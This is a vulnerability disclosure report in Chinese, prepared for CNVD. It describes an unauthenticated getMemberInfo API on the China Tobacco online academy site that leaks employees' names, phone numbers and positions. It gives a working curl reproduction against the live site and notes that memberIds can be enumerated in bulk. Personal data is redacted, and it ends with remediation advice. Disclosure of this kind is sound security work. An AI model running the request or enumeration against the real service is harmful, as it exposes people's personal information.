# CNVD 漏洞报告（可提交格式）

> 目标系统：mooc.ctt.cn（中国烟草网络学院）
> 漏洞发现日期：2026-12-09
> 所有 PII/账号已脱敏（姓名/手机号/userid/组织ID 用占位符）

---

## 报告：中国烟草网络学院 getMemberInfo 接口未授权访问导致敏感信息泄露

### 基本信息

| 项 | 内容 |
|---|---|
| 漏洞名称 | 中国烟草网络学院 getMemberInfo 接口未授权访问导致敏感信息泄露 |
| 漏洞类型 | 未授权访问（CWE-306）+ 敏感信息泄露（CWE-200） |
| 危害等级 | **高危** |
| 影响产品 | 中国烟草网络学院（https://mooc.ctt.cn） |

### 漏洞描述

`/api/v1/human/member/getMemberInfo` 接口**未做鉴权**：不携带任何 Authorization 头、Cookie、会话信息，即可通过 `memberId` 参数查询用户个人信息（姓名、手机号、年龄、职务、岗位属性、组织）。

同域其他接口（`human/task`、`chapter-progress`、`course-info-progress`、`center-page` 等）在无凭证时均返回 `401`，唯独该接口返回 `HTTP 200` 并回显完整个人信息，属于孤立的未授权访问接口。

### 影响范围

- 未授权即可读取任意 `memberId` 对应用户的姓名、手机号、年龄、职务、岗位属性、组织名称、工号、性别；
- `memberId` 为 UUID v1（时间戳+MAC），且可从业务接口（如 `human/task`）批量获取，存在批量枚举的潜在风险；
- 泄露个人信息违反《数据安全法》《个人信息保护法》相关规定。

> 诚实边界：本次实测验证的是「无凭证读取指定 memberId 的个人信息」（含执行者本人账号），跨用户批量枚举的**潜在影响**基于 memberId 可枚举性推断，未做批量拉取（遵守合规边界）。

### 复现步骤

```bash
# 无需任何凭证（无 Authorization 头、无 Cookie）
curl 'https://mooc.ctt.cn/api/v1/human/member/getMemberInfo?memberId=<任意memberId>' \
  -H 'Accept: application/json'
```

完整请求/响应证据（含 HTTP status、请求头、时间戳）：`evidence/cnvd/getMemberInfo_noauth_<id>.verbose.txt`

响应（脱敏）：
```json
{
  "age": 39,
  "dutyName": "员工",
  "dutyPropertyName": "专卖管理",
  "fullName": "<脱敏姓名>",
  "id": "<脱敏memberId>",
  "jobNo": null,
  "organization": {"id": "<脱敏组织ID>", "name": "专卖办"},
  "phoneNumber": "<脱敏手机号>",
  "rankName": "无",
  "sex": 0
}
```

鉴权对比（同域其他接口，均无凭证）：
- `human/task` → HTTP 422（有鉴权）
- `chapter-progress` / `course-info-progress` / `center-page` → HTTP 401（有鉴权）
- **仅 `getMemberInfo` → HTTP 200 返回 PII（未鉴权）**

### 修复建议

1. 该接口强制鉴权（校验 Authorization 头 / 会话 token）；
2. 服务端校验 memberId 归属（只能查询本人信息）；
3. 敏感字段（手机号）脱敏返回或最小化返回字段；
4. 增加访问频率限制，防止基于 UUID 枚举的批量拉取。

---

## 证据文件索引

| 证据 | 路径 | 内容 |
|---|---|---|
| 未鉴权完整请求/响应 | `tobacco-re/evidence/cnvd/getMemberInfo_noauth_<id>.verbose.txt` | curl -v 输出（HTTP status + 请求头 + 时间戳 + 响应 body） |
| 带 token 对比响应 | `tobacco-re/evidence/cnvd/getMemberInfo_auth.json` | 与无 token 响应一致，证明不检查鉴权 |
| 复现脚本 | `tobacco-re/evidence/cnvd/fetch_noauth.sh` | 一键复现未鉴权请求 |
| 接口鉴权梳理 | `reverse/INTERFACE_AUTH.md` | 9 接口鉴权测试存档 |
